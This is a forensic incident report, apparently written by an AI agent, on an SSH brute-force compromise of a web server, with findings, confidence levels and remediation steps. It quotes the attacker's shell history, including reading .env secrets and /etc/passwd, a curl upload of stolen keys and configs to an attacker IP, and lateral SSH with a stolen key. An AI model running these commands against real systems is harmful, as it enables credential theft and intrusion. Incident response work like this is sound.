All 7 claims accepted. Here is the final report.

---

# Incident Report — web01 Compromise

## Summary

On **April 13 at 02:11 UTC**, an external attacker at **198.51.100.147** brute-forced the SSH password of the **`deploy`** service account and gained interactive shell access. The attacker performed reconnaissance, **exfiltrated application secrets, configuration files, and SSH private keys** to their own server, attempted lateral movement to an internal host, and then disconnected. No persistence was established — this was a smash-and-grab operation.

---

## Findings

### 1. Initial Access — SSH Brute Force (CONFIRMED)

- **Attacker IP:** `198.51.100.147`
- **Target account:** `deploy`
- **Method:** 46 automated password guesses in ~2 minutes (one every 3 seconds), from 02:11:00 to 02:13:15
- **Outcome:** Password cracked. Successful login at **02:13:22** (auth.log line 271)
- **Root cause:** SSH password authentication was enabled, and the `deploy` account had a weak/guessable password
- **Confidence: HIGH** — directly observable in auth.log lines 225–271, independently verified

### 2. Reconnaissance (CONFIRMED)

After logging in, the attacker ran:
- `id` / `uname -a` — host identification
- `cat /etc/passwd` — user enumeration
- `ls -la /var/www/shop` — application discovery
- `cat /var/www/shop/.env` — read application secrets directly

**Confidence: HIGH** — recorded in deploy's `.bash_history` lines 14–18

### 3. Data Exfiltration (CONFIRMED)

The attacker stole three categories of sensitive data:

| What was taken | Why it matters |
|---|---|
| `/var/www/shop/.env` | Database credentials, API keys, app secrets |
| `/var/www/shop/config/` | Full application configuration |
| `/home/deploy/.ssh/` | SSH private keys (enables impersonation of deploy on any host that trusts this key) |

**Exfiltration method:**
1. `tar czf /tmp/.c.tgz` — bundled everything into a hidden archive
2. `curl -s -T /tmp/.c.tgz http://198.51.100.147:8000/u` — uploaded to a listener on the attacker's IP
3. `rm -f /tmp/.c.tgz` — deleted the local copy to cover tracks

**Confidence: HIGH** — recorded in deploy's `.bash_history` lines 19–21

### 4. Lateral Movement Attempt (INFERENCE)

The attacker used the stolen SSH key to reach another internal host:
```
ssh -o StrictHostKeyChecking=no -i ~/.ssh/id_ed25519 deploy@10.20.0.31 'hostname; id'
```

**Confidence: MEDIUM** — the command is in `.bash_history` (line 23), but whether it succeeded cannot be determined from web01 evidence alone. Host **10.20.0.31** should be investigated immediately.

### 5. No Persistence Established (CONFIRMED)

Full persistence scans (cron, systemd, authorized_keys, /etc/passwd, shell init, ld.so.preload, rc.local, webshells) returned clean. No new accounts were created. The attacker did not leave a backdoor on this host.

**Confidence: HIGH** — verified by `find_persistence`, `auth_user_events`, and `find_webshells` all returning clean

---

## What Was Not Found

- No webshells dropped
- No backdoor user accounts created
- No sudo escalation by the attacker (the `deploy` account's sudo was not used)
- No AI/agent-driven attack signatures
- Background scanner noise from 15 other IPs (1 attempt each, common usernames like admin/oracle/test) — routine internet scanning, not related to this incident

---

## Immediate Remediation Actions

1. **Rotate all credentials** in `/var/www/shop/.env` — database passwords, API keys, secrets are compromised
2. **Revoke and regenerate** deploy's SSH key pair (`id_ed25519`) on all hosts that trusted it
3. **Disable SSH password authentication** — set `PasswordAuthentication no` in sshd_config
4. **Investigate 10.20.0.31** — the attacker attempted lateral movement there using the stolen key
5. **Reset the deploy account password** to a strong random value (or disable password entirely)
6. **Review deploy's access scope** — a deployment service account should not need interactive SSH login from the internet